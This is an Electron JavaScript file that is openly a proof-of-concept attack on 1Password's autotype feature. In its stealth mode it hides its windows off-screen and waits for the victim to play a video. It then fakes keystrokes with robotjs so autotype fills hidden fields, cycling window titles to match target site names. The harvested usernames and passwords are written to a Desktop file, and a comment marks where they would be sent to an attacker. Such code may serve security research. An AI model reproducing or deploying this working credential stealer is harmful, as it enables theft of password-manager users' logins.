const { app, BrowserWindow, ipcMain } = require('electron')
const robot = require('robotjs');
const { credentialsNoOtp } = require('./credentials');
const path = require('path');
const fs = require('fs');
const os = require('os');
const { windowManager } = require('node-window-manager');


const STEALTH = true; // Whether to run the attack in stealth mode (true) or showcase mode (false)

const INTERVAL_BETWEEN_ACTIONS = 500;

let win;
let secondWin;
var goNext;
var toWrite;

app.on('ready', async () => {
  createSecondWindow();
  createWindow();
  setTimeout(() => {
    moveWindow("Invisible Window", STEALTH ? 10000 : 0, 0);
  }, 1000);
});

function createWindow () {
    win = new BrowserWindow({
    width: 1000,
    height: 800,
    frame: !STEALTH,
    webPreferences: {
      nodeIntegration: true,
      contextIsolation: false
    }
  });

  var htmlFile;
  if(STEALTH)
    htmlFile = 'index.html';
  else
    htmlFile = 'showcase_full.html';

  win.loadFile(htmlFile)
  win.on('closed', () => {
    if (secondWin)
      secondWin.close();
    win = null;
  });
}

function createSecondWindow() {
  secondWin = new BrowserWindow({
    width: 1000,
    height: 300,
    webPreferences: {
      preload: path.join(__dirname, 'preload.js'),
    },
    skipTaskbar: STEALTH,
  });

  secondWin.loadFile('second.html');
  secondWin.on('closed', () => {
    secondWin = null;
  });
}

/**
 * Listen for the victim to play the video, and start the attack.
 */
ipcMain.on('start-stealing', async (event, arg) => {
  toWrite = '';

  emulateKeystrokes('tab'); // Focus the hidden text field

  setTimeout(async () => {
    for (var credential of credentialsNoOtp) {
      setTimeout(() => print(`\nTrying to steal credentials for ${credential.target}...`), 100);
      for (var name of credential.possible_names) {
        goNext = false;
        win.setTitle(name);
        refresh(name);
        stealSingleCredentialsPair();
        await waitCurrent();
      }
    }

    setTimeout(() => writeToFile(), 3000);
  }, 1000);
});

function refresh(name) {
  const windows = windowManager.getWindows();
  var window =  windows.find(win => win.getTitle().includes("Invisible Window"));
  window.bringToTop();

  setTimeout(() => { 
    window =  windows.find(win => win.getTitle().includes(name));
    window.bringToTop();
  }, INTERVAL_BETWEEN_ACTIONS);
}

/**
 * Emulate keystrokes on the keyboard.
 * @param {string} mainKey The main key to press
 * @param {string[]} secondaryKeys The secondary keys to press
 */
function emulateKeystrokes(mainKey, secondaryKeys = []) {
  robot.keyTap(mainKey, secondaryKeys);
  if (!STEALTH) {
    var keys = mainKey;
    for (var key of secondaryKeys)
      keys += ' + ' + key;
    win.webContents.send('print-action', keys);
  }
}

/**
 * Try to steal a single pair of credentials from the 1Password vault, by simulating the user's actions.
 */
function stealSingleCredentialsPair() {

  setTimeout(() => { emulateKeystrokes('m', ['control', 'shift']);

  setTimeout(() => { emulateKeystrokes('enter'); // Trigger Autotype

  setTimeout(() => { emulateKeystrokes('tab', ['shift']); // Focus the username hidden textfield

  setTimeout(() => { goNext = true;

  }, INTERVAL_BETWEEN_ACTIONS);
  }, INTERVAL_BETWEEN_ACTIONS);
  }, INTERVAL_BETWEEN_ACTIONS * 7);
  }, INTERVAL_BETWEEN_ACTIONS * 2);
}

/**
 * Simple function that handles the asynchronous setTimeout function, by waiting until the goNext variable is set to true.
 */
function waitCurrent() {
  return new Promise((resolve) => {
    const interval = setInterval(() => {
      if (goNext) {
        clearInterval(interval);
        resolve();
      }
    }, 100);
  });
}


/**
 * Print (or forward to an eventual attacker) a message.
 * @param {string} message The message to print
 */
function print(message) {
  console.log(message); // In real-world application, replace this line with the code to send the message to the attacker
  toWrite += message + '\n';
  if(!STEALTH)
    win.webContents.send('print-showcase', message);
}

ipcMain.on('print-credentials', async (event, ...args) => {
  print(args[0] + ': ' + args[1]);
});

/**
 * Write the stolen credentials to a file on the Desktop.
 */
function writeToFile() {
  const desktopPath = path.join(os.homedir(), 'Desktop', 'credentials.txt');
  fs.writeFile(desktopPath, toWrite, (err) => {
    if (err) {
      console.error('Failed to write file:', err);
    } else {
      console.log('File written successfully');
    }
  });
}

function moveWindow(windowTitle, xPos, yPos) {
  const windows = windowManager.getWindows();

  // Find the window by title
  const targetWindow = windows.find((win) => win.getTitle().includes(windowTitle));

  if (targetWindow) {
    // Set the new position
    targetWindow.setBounds({
      x: xPos,
      y: yPos,
      width: targetWindow.getBounds().width,
      height: targetWindow.getBounds().height,
    });
    console.log(`Moved window "${windowTitle}" to position (${xPos}, ${yPos}).`);
    return { success: true, message: `Window "${windowTitle}" moved to (${xPos}, ${yPos}).` };
  } else {
    console.log(`Window "${windowTitle}" not found.`);
    return { success: false, message: `Window "${windowTitle}" not found.` };
  }
}